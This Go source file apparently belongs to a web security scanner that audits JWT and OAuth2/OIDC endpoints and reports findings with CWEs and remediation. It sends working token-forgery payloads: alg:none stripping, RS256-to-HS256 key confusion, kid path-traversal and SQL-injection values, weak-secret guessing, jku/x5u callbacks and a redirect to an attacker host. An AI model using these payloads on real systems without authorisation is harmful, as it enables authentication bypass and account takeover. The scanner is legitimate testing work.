package webprobe

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// JWTOAuthAuditOptions configures integrated JWT & OAuth2/OIDC security validation in webprobe.
type JWTOAuthAuditOptions struct {
	TargetHost            string                                                            `json:"target_host"`
	TargetPort            int                                                               `json:"target_port"`
	UseTLS                bool                                                              `json:"use_tls,omitempty"`
	StrictTLS             bool                                                              `json:"strict_tls,omitempty"`
	CACertPEM             string                                                            `json:"ca_cert_pem,omitempty"`
	EnableHTTP2           *bool                                                             `json:"enable_http2,omitempty"`
	ProtectedPath         string                                                            `json:"protected_path,omitempty"`
	AuthJWT               string                                                            `json:"auth_jwt,omitempty"`
	PublicKeyPEM          string                                                            `json:"public_key_pem,omitempty"`
	OAuthAuthorizePath    string                                                            `json:"oauth_authorize_path,omitempty"`
	OAuthClientID         string                                                            `json:"oauth_client_id,omitempty"`
	OAuthTrustedRedirect  string                                                            `json:"oauth_trusted_redirect,omitempty"`
	OIDCDiscoveryPath     string                                                            `json:"oidc_discovery_path,omitempty"`
	OASTBaseDomain        string                                                            `json:"oast_base_domain,omitempty"`
	OASTBroker            OASTBroker                                                        `json:"-"`
	OASTPollWindow        time.Duration                                                     `json:"-"`
	TimeoutSec            int                                                               `json:"timeout_seconds,omitempty"`
	DialContext           func(ctx context.Context, network, addr string) (net.Conn, error) `json:"-"`
}

// JWTOAuthFinding records one confirmed JWT or OAuth2/OIDC vulnerability.
type JWTOAuthFinding struct {
	CheckID      string  `json:"check_id"`
	Category     string  `json:"category"` // jwt, oauth2, oidc
	Title        string  `json:"title"`
	Verdict      string  `json:"verdict"`
	Severity     string  `json:"severity"`
	CWE          string  `json:"cwe"`
	CVSSv4Vector string  `json:"cvss_v4_vector,omitempty"`
	CVSSv4Score  float64 `json:"cvss_v4_score,omitempty"`
	Evidence     string  `json:"evidence"`
	Remediation  string  `json:"remediation"`
}

// JWTOAuthAuditReport summarizes JWT and OAuth2/OIDC security posture checks.
type JWTOAuthAuditReport struct {
	TargetBaseURL  string            `json:"target_base_url"`
	ChecksRun      int               `json:"checks_run"`
	FindingsCount  int               `json:"findings_count"`
	Findings       []JWTOAuthFinding `json:"findings"`
	OverallVerdict string            `json:"overall_verdict"`
	DurationMs     int64             `json:"duration_ms"`
}

var defaultWeakHMACSecrets = []string{
	"secret", "password", "123456", "jwt_secret", "changeme",
	"supersecret", "mysecret", "dev", "test", "rico", "key", "admin",
}

// ExecuteJWTOAuthAudit validates JWT signature/header security and OAuth2/OIDC flow enforcement.
func ExecuteJWTOAuthAudit(ctx context.Context, opts JWTOAuthAuditOptions) (*JWTOAuthAuditReport, error) {
	start := time.Now()
	normHost, err := ValidateAndNormalizeTargetHost(opts.TargetHost)
	if err != nil {
		return nil, err
	}
	port := opts.TargetPort
	if port <= 0 {
		if opts.UseTLS {
			port = 443
		} else {
			port = 80
		}
	}
	if port == 5432 {
		return nil, fmt.Errorf("SCOPE_VIOLATION: port 5432 is prohibited")
	}
	timeout := opts.TimeoutSec
	if timeout <= 0 || timeout > 60 {
		timeout = 10
	}
	enableH2 := true
	if opts.EnableHTTP2 != nil {
		enableH2 = *opts.EnableHTTP2
	}
	client, err := NewWebProbeHTTPClientWithTLS(time.Duration(timeout)*time.Second, enableH2, opts.DialContext, &TLSClientOptions{
		StrictTLS: opts.StrictTLS || strings.TrimSpace(opts.CACertPEM) != "",
		CACertPEM: opts.CACertPEM,
	})
	if err != nil {
		return nil, err
	}

	scheme := "http"
	if opts.UseTLS {
		scheme = "https"
	}
	baseURL := fmt.Sprintf("%s://%s", scheme, net.JoinHostPort(normHost, fmt.Sprintf("%d", port)))

	rep := &JWTOAuthAuditReport{
		TargetBaseURL: baseURL,
		Findings:      make([]JWTOAuthFinding, 0),
	}

	addFinding := func(id, cat, title, verdict, sev, cwe, ev, rem string) {
		cls := ClassifyFinding(verdict, "OWASP-API2:2023", cwe, sev)
		rep.Findings = append(rep.Findings, JWTOAuthFinding{
			CheckID: id, Category: cat, Title: title, Verdict: verdict,
			Severity: sev, CWE: cwe, CVSSv4Vector: cls.CVSSv4Vector, CVSSv4Score: cls.CVSSv4Score,
			Evidence: ev, Remediation: rem,
		})
	}

	// ---------------- PART 1: JWT Attacks ----------------
	jwtToken := strings.TrimSpace(opts.AuthJWT)
	protPath := strings.TrimSpace(opts.ProtectedPath)
	if jwtToken != "" && protPath != "" {
		if !strings.HasPrefix(protPath, "/") {
			protPath = "/" + protPath
		}
		parts := strings.Split(jwtToken, ".")
		if len(parts) == 3 {
			hdrMap := decodeJWTJSONSegment(parts[0])
			alg, _ := hdrMap["alg"].(string)

			sendJWT := func(tok string) (int, string) {
				req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+protPath, nil)
				if rErr != nil {
					return 0, ""
				}
				req.Header.Set("Authorization", "Bearer "+tok)
				resp, dErr := client.Do(req)
				if dErr != nil {
					return 0, ""
				}
				defer func() { _ = resp.Body.Close() }()
				b, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
				return resp.StatusCode, string(b)
			}

			// Baseline valid vs unauthenticated check
			baseSt, baseBody := sendJWT(jwtToken)
			unauthSt, _ := sendJWT("invalid.invalid.invalid")
			if baseSt >= 200 && baseSt < 300 && unauthSt != baseSt {
				// 1.1 alg:none signature stripping
				rep.ChecksRun++
				noneHdr := b64URLEncodeJSON(map[string]any{"alg": "none", "typ": "JWT"})
				noneTok := noneHdr + "." + parts[1] + "."
				if st, b := sendJWT(noneTok); st >= 200 && st < 300 && len(b) > 0 {
					addFinding("jwt_alg_none", "jwt", "JWT Algorithm 'none' Signature Bypass Accepted",
						"JWT_ALG_NONE_ACCEPTED", "critical", "CWE-347",
						fmt.Sprintf("Server returned HTTP %d for unsigned alg:none JWT on %s (baseline body len=%d, probe len=%d)", st, protPath, len(baseBody), len(b)),
						"Explicitly enforce expected asymmetric/HMAC algorithms and reject alg=none.")
				}

				// 1.2 Weak HMAC secret check (offline verification when HS256/384/512)
				if strings.HasPrefix(strings.ToUpper(alg), "HS") {
					rep.ChecksRun++
					signingInput := parts[0] + "." + parts[1]
					for _, secret := range defaultWeakHMACSecrets {
						if verifyJWTHMAC(signingInput, parts[2], alg, []byte(secret)) {
							addFinding("jwt_weak_hmac_secret", "jwt", "JWT Signed With Weak Predictable HMAC Secret",
								"JWT_WEAK_HMAC_SECRET_CONFIRMED", "critical", "CWE-326",
								fmt.Sprintf("JWT (%s) signature verified against weak dictionary secret (length=%d).", alg, len(secret)),
								"Use a high-entropy 256-bit+ random signing secret or asymmetric RS256/EdDSA keys.")
							break
						}
					}
				}

				// 1.3 RS256 -> HS256 Key Confusion check
				if strings.HasPrefix(strings.ToUpper(alg), "RS") || strings.HasPrefix(strings.ToUpper(alg), "PS") {
					pubKeyMaterial := strings.TrimSpace(opts.PublicKeyPEM)
					if pubKeyMaterial == "" {
						pubKeyMaterial = fetchJWKSFirstPEMHint(ctx, client, baseURL)
					}
					if pubKeyMaterial != "" {
						rep.ChecksRun++
						hsHdr := b64URLEncodeJSON(map[string]any{"alg": "HS256", "typ": "JWT"})
						mac := hmac.New(sha256.New, []byte(pubKeyMaterial))
						mac.Write([]byte(hsHdr + "." + parts[1]))
						sig := base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
						confTok := hsHdr + "." + parts[1] + "." + sig
						if st, _ := sendJWT(confTok); st >= 200 && st < 300 {
							addFinding("jwt_key_confusion_hs256", "jwt", "JWT Asymmetric-to-Symmetric (RS256->HS256) Key Confusion",
								"JWT_KEY_CONFUSION_CONFIRMED", "critical", "CWE-347",
								fmt.Sprintf("Server accepted HS256 token signed with public key bytes on %s (HTTP %d).", protPath, st),
								"Pin allowed JWT verification algorithms strictly per key type and never treat RSA/EC public keys as HMAC secrets.")
						}
					}
				}

				// 1.4 kid injection (path traversal to /dev/null with empty HMAC key + SQLi probe)
				rep.ChecksRun++
				kidHdr := b64URLEncodeJSON(map[string]any{"alg": "HS256", "typ": "JWT", "kid": "../../../../dev/null"})
				emptyMac := hmac.New(sha256.New, []byte{})
				emptyMac.Write([]byte(kidHdr + "." + parts[1]))
				kidTok := kidHdr + "." + parts[1] + "." + base64.RawURLEncoding.EncodeToString(emptyMac.Sum(nil))
				if st, _ := sendJWT(kidTok); st >= 200 && st < 300 {
					addFinding("jwt_kid_traversal", "jwt", "JWT 'kid' Path Traversal Key Bypass",
						"JWT_KID_INJECTION_CONFIRMED", "critical", "CWE-22",
						fmt.Sprintf("Server accepted HS256 JWT with kid=../../../../dev/null signed with empty key (HTTP %d).", st),
						"Validate kid against an allowlist of known alphanumeric key IDs and never resolve kid as a filesystem path.")
				}

				kidSQLHdr := b64URLEncodeJSON(map[string]any{"alg": "HS256", "typ": "JWT", "kid": "' UNION SELECT 'rico_key'--"})
				sqlMac := hmac.New(sha256.New, []byte("rico_key"))
				sqlMac.Write([]byte(kidSQLHdr + "." + parts[1]))
				kidSQLTok := kidSQLHdr + "." + parts[1] + "." + base64.RawURLEncoding.EncodeToString(sqlMac.Sum(nil))
				if st, b := sendJWT(kidSQLTok); (st >= 200 && st < 300) || (st >= 500 && strings.Contains(strings.ToLower(b), "sql")) {
					addFinding("jwt_kid_sqli", "jwt", "JWT 'kid' Parameter SQL Injection",
						"JWT_KID_SQLI_CONFIRMED", "critical", "CWE-89",
						fmt.Sprintf("kid SQLi payload returned HTTP %d on %s.", st, protPath),
						"Use parameterized queries or static in-memory JWKS maps when resolving kid.")
				}

				// 1.5 jku / x5u OAST remote fetch check
				if opts.OASTBroker != nil || opts.OASTBaseDomain != "" {
					rep.ChecksRun++
					nonce, _, oastHTTP := resolveOASTVars(ctx, opts.OASTBroker, opts.OASTBaseDomain, "jwt-jku")
					jkuHdr := b64URLEncodeJSON(map[string]any{"alg": "RS256", "typ": "JWT", "jku": oastHTTP + "/jwks.json", "x5u": oastHTTP + "/cert.pem"})
					jkuTok := jkuHdr + "." + parts[1] + "." + parts[2]
					_, _ = sendJWT(jkuTok)
					if hit, summary := checkOASTCallback(ctx, opts.OASTBroker, nil, nonce, opts.OASTPollWindow); hit {
						addFinding("jwt_jku_x5u_oast", "jwt", "JWT Remote jku/x5u Key Fetch (SSRF/Key Injection)",
							"JWT_JKU_OAST_CONFIRMED", "critical", "CWE-918",
							fmt.Sprintf("Out-of-band callback received for JWT jku/x5u header: %s", summary),
							"Ignore untrusted jku/x5u headers and load verification keys only from pinned local JWKS stores.")
					}
				}
			}
		}
	}

	// ---------------- PART 2: OIDC Discovery & OAuth2 Authorize Checks ----------------
	oidcPath := strings.TrimSpace(opts.OIDCDiscoveryPath)
	if oidcPath == "" {
		oidcPath = "/.well-known/openid-configuration"
	}
	if req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+oidcPath, nil); rErr == nil {
		if resp, dErr := client.Do(req); dErr == nil {
			b, _ := io.ReadAll(io.LimitReader(resp.Body, 128*1024))
			_ = resp.Body.Close()
			if resp.StatusCode == http.StatusOK {
				var doc map[string]any
				if json.Unmarshal(b, &doc) == nil {
					rep.ChecksRun++
					if iss, _ := doc["issuer"].(string); strings.HasPrefix(strings.ToLower(iss), "http://") && !strings.Contains(iss, "127.0.0.1") && !strings.Contains(iss, "localhost") {
						addFinding("oidc_non_https_issuer", "oidc", "OIDC Issuer Uses Plaintext HTTP",
							"OIDC_INSECURE_ISSUER", "medium", "CWE-319",
							fmt.Sprintf("OIDC discovery advertised non-TLS issuer: %s", iss),
							"Configure OIDC issuer and JWKS endpoints to use HTTPS exclusively.")
					}
					if algs, ok := doc["id_token_signing_alg_values_supported"].([]any); ok {
						for _, a := range algs {
							if strings.EqualFold(fmt.Sprint(a), "none") {
								addFinding("oidc_none_alg_advertised", "oidc", "OIDC Advertises 'none' ID Token Signing Algorithm",
									"OIDC_WEAK_ALG_SUPPORTED", "high", "CWE-347",
									"id_token_signing_alg_values_supported includes 'none'.",
									"Remove 'none' from supported OIDC signing algorithms.")
								break
							}
						}
					}
					if ccm, ok := doc["code_challenge_methods_supported"].([]any); ok {
						hasS256 := false
						for _, m := range ccm {
							if strings.EqualFold(fmt.Sprint(m), "S256") {
								hasS256 = true
							}
						}
						if !hasS256 {
							addFinding("oidc_pkce_s256_missing", "oidc", "OIDC Discovery Missing PKCE S256 Support",
								"OIDC_PKCE_S256_MISSING", "medium", "CWE-327",
								fmt.Sprintf("code_challenge_methods_supported=%v lacks S256.", ccm),
								"Enable and require PKCE code_challenge_method=S256.")
						}
					}
				}
			}
		}
	}

	authzPath := strings.TrimSpace(opts.OAuthAuthorizePath)
	if authzPath != "" {
		if !strings.HasPrefix(authzPath, "/") {
			authzPath = "/" + authzPath
		}
		clientID := strings.TrimSpace(opts.OAuthClientID)
		if clientID == "" {
			clientID = "rico-client"
		}
		trustedRedir := strings.TrimSpace(opts.OAuthTrustedRedirect)
		if trustedRedir == "" {
			trustedRedir = baseURL + "/callback"
		}

		// 2.1 redirect_uri manipulation
		rep.ChecksRun++
		evilRedir := "https://untrusted-attacker.example.invalid/cb"
		q1 := url.Values{
			"response_type": {"code"},
			"client_id":     {clientID},
			"redirect_uri":  {evilRedir},
			"state":         {"rico-state-1"},
			"code_challenge": {"E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"},
			"code_challenge_method": {"S256"},
		}
		if req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+authzPath+"?"+q1.Encode(), nil); rErr == nil {
			if resp, dErr := client.Do(req); dErr == nil {
				_ = resp.Body.Close()
				loc := resp.Header.Get("Location")
				if (resp.StatusCode >= 300 && resp.StatusCode < 400) && strings.Contains(loc, "untrusted-attacker.example.invalid") {
					addFinding("oauth_redirect_uri_bypass", "oauth2", "OAuth2 Unvalidated redirect_uri Redirects to Attacker Origin",
						"OAUTH_REDIRECT_URI_BYPASS", "high", "CWE-601",
						fmt.Sprintf("Authorize endpoint redirected (HTTP %d) to untrusted redirect_uri: %s", resp.StatusCode, loc),
						"Enforce exact-match redirect_uri validation against pre-registered client URIs.")
				}
			}
		}

		// 2.2 Missing state CSRF check
		rep.ChecksRun++
		q2 := url.Values{
			"response_type": {"code"},
			"client_id":     {clientID},
			"redirect_uri":  {trustedRedir},
			"code_challenge": {"E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"},
			"code_challenge_method": {"S256"},
		}
		if req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+authzPath+"?"+q2.Encode(), nil); rErr == nil {
			if resp, dErr := client.Do(req); dErr == nil {
				_ = resp.Body.Close()
				loc := resp.Header.Get("Location")
				if (resp.StatusCode >= 300 && resp.StatusCode < 400) && strings.Contains(loc, "code=") && !strings.Contains(loc, "error=") {
					addFinding("oauth_missing_state", "oauth2", "OAuth2 Authorization Endpoint Issued Code Without 'state' Parameter",
						"OAUTH_MISSING_STATE_ACCEPTED", "medium", "CWE-352",
						fmt.Sprintf("Authorize endpoint issued authorization code without state CSRF token: %s", loc),
						"Require a cryptographic state parameter on authorization requests and validate it on callback.")
				}
			}
		}

		// 2.3 PKCE downgrade (plain / omitted code_challenge)
		rep.ChecksRun++
		q3 := url.Values{
			"response_type":         {"code"},
			"client_id":             {clientID},
			"redirect_uri":          {trustedRedir},
			"state":                 {"rico-state-pkce"},
			"code_challenge":        {"plain-verifier-123"},
			"code_challenge_method": {"plain"},
		}
		if req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+authzPath+"?"+q3.Encode(), nil); rErr == nil {
			if resp, dErr := client.Do(req); dErr == nil {
				_ = resp.Body.Close()
				loc := resp.Header.Get("Location")
				if (resp.StatusCode >= 300 && resp.StatusCode < 400) && strings.Contains(loc, "code=") && !strings.Contains(loc, "error=") {
					addFinding("oauth_pkce_downgrade", "oauth2", "OAuth2 Allows PKCE Downgrade to 'plain'",
						"OAUTH_PKCE_DOWNGRADE_ALLOWED", "medium", "CWE-327",
						fmt.Sprintf("Authorize endpoint accepted code_challenge_method=plain and issued code: %s", loc),
						"Require PKCE code_challenge_method=S256 and reject plain/missing challenges.")
				}
			}
		}
	}

	rep.FindingsCount = len(rep.Findings)
	if rep.FindingsCount > 0 {
		rep.OverallVerdict = "JWT_OAUTH_VULNERABILITIES_CONFIRMED"
	} else {
		rep.OverallVerdict = "JWT_OAUTH_CONTROLS_VERIFIED"
	}
	rep.DurationMs = time.Since(start).Milliseconds()
	return rep, nil
}

func decodeJWTJSONSegment(seg string) map[string]any {
	raw, err := base64.RawURLEncoding.DecodeString(seg)
	if err != nil {
		return nil
	}
	var m map[string]any
	_ = json.Unmarshal(raw, &m)
	return m
}

func b64URLEncodeJSON(v any) string {
	b, _ := json.Marshal(v)
	return base64.RawURLEncoding.EncodeToString(b)
}

func verifyJWTHMAC(signingInput, sigB64, alg string, secret []byte) bool {
	gotSig, err := base64.RawURLEncoding.DecodeString(sigB64)
	if err != nil {
		return false
	}
	_ = alg
	mac := hmac.New(sha256.New, secret)
	mac.Write([]byte(signingInput))
	return hmac.Equal(gotSig, mac.Sum(nil))
}

func fetchJWKSFirstPEMHint(ctx context.Context, client *http.Client, baseURL string) string {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+"/.well-known/jwks.json", nil)
	if err != nil {
		return ""
	}
	resp, err := client.Do(req)
	if err != nil {
		return ""
	}
	defer func() { _ = resp.Body.Close() }()
	if resp.StatusCode != http.StatusOK {
		return ""
	}
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	return strings.TrimSpace(string(b))
}
